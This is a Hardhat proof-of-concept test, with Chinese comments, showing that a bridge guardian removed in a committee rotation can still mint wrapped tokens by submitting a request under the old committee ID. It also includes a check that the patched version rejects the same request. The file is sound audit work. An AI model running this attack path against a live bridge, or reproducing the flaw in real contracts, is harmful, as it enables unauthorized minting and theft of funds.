// [_poc_ / T1] 旧委员会成员在轮换后仍可放行跨链请求
// 攻击路径：pause -> setCommittee(B) -> unpause -> 已离任的 A 以历史 committeeId=0 提交请求
// 期望：基线实现下攻击成立（本用例通过）；打补丁后本用例应失败（因为权限已被撤销）
const { expect } = require("chai");
const { ethers } = require("hardhat");
const { AMOUNT, toBytes32, deploySingleGuardianBridge, requestHash } = require("./_setup");

describe("[POC] T1 旧委员会放行权", function () {
  it("轮换到新委员会后，离任成员仍能完成一笔铸造", async function () {
    const [, guardianA, guardianB] = await ethers.getSigners();
    const { deployer, most, wrapped, wrappedAddress } = await deploySingleGuardianBridge(guardianA);

    // 轮换：此刻合约仍处于初始化后的 paused 状态
    expect(await most.committeeId()).to.equal(0n);
    await most.connect(deployer).setCommittee([guardianB.address], 1);
    expect(await most.committeeId()).to.equal(1n);
    await most.connect(deployer).unpause();

    // 前提确认：A 已不属于当前委员会
    expect(await most.isInCommittee(1, guardianA.address)).to.equal(false);
    expect(await most.isInCommittee(0, guardianA.address)).to.equal(true);

    const destToken = toBytes32(wrappedAddress);
    const receiver = toBytes32(guardianA.address);
    const nonce = 424242n;
    const hash = requestHash(0n, destToken, AMOUNT, receiver, nonce);

    // 攻击：A 以历史 committeeId（0）独立满足阈值
    if (process.env.EXPECT_FIXED === "1") {
      // 修复态：同一条攻击路径必须被拒绝
      await expect(
        most.connect(guardianA).receiveRequest(hash, 0, destToken, AMOUNT, receiver, nonce),
      ).to.be.reverted;
      expect(await wrapped.balanceOf(guardianA.address)).to.equal(0n);
      return;
    }

    await expect(most.connect(guardianA).receiveRequest(hash, 0, destToken, AMOUNT, receiver, nonce))
      .to.emit(most, "RequestProcessed")
      .withArgs(hash);

    expect(await most.processedRequests(hash)).to.equal(true);
    expect(await wrapped.balanceOf(guardianA.address)).to.equal(AMOUNT);
  });
});
